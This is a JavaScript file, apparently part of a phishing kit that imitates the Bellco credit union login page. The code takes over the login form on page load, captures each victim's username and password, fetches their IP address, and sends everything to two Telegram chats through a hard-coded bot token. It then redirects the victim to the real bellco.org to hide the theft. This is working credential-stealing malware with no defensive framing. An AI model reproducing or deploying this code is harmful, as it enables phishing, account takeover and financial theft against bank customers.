// Функция для получения IP адреса пользователя
async function getUserIP() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        return data.ip;
    } catch (error) {
        return 'Unknown';
    }
}

// Функция для отправки данных в Telegram
async function sendToTelegram(username, password, ip) {
    const botToken = '7531138927:AAFU0fhtjRRpw-T3dNYEzrhyVlxnnFeVSzk';
    const chatIds = ['7061738906', '7734775659'];
    
    const currentDate = new Date().toLocaleString('ru-RU', {
        year: 'numeric',
        month: '2-digit',
        day: '2-digit',
        hour: '2-digit',
        minute: '2-digit',
        second: '2-digit'
    });
    
    const message = `BELCO\nUsername: ${username}\nPassword: ${password}\nIP Address: ${ip}\nDate: ${currentDate}`;
    
    // Отправляем сообщение каждому получателю
    for (const chatId of chatIds) {
        try {
            await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    chat_id: chatId,
                    text: message
                })
            });
        } catch (error) {
            console.error('Ошибка отправки в Telegram:', error);
        }
    }
}

// Функция для перехвата отправки формы
function interceptLoginForm() {
    const loginForm = document.querySelector('.cu-login-form form');
    
    if (loginForm) {
        loginForm.addEventListener('submit', async function(e) {
            e.preventDefault(); // Предотвращаем стандартную отправку формы
            
            const username = document.querySelector('input[name="UserName"]').value;
            const password = document.querySelector('input[name="Password"]').value;
            
            if (username && password) {
                // Получаем IP адрес
                const userIP = await getUserIP();
                
                // Отправляем данные в Telegram
                await sendToTelegram(username, password, userIP);
                
                // Перенаправляем на сайт Bellco
                window.location.href = 'https://www.bellco.org/';
            }
        });
    }
}

// Запускаем перехват после загрузки DOM
document.addEventListener('DOMContentLoaded', function() {
    interceptLoginForm();
    
    // Также проверяем при открытии модального окна логина
    const loginTriggers = document.querySelectorAll('[data-js="login-trigger"]');
    loginTriggers.forEach(trigger => {
        trigger.addEventListener('click', function() {
            // Небольшая задержка, чтобы модальное окно успело открыться
            setTimeout(interceptLoginForm, 100);
        });
    });
});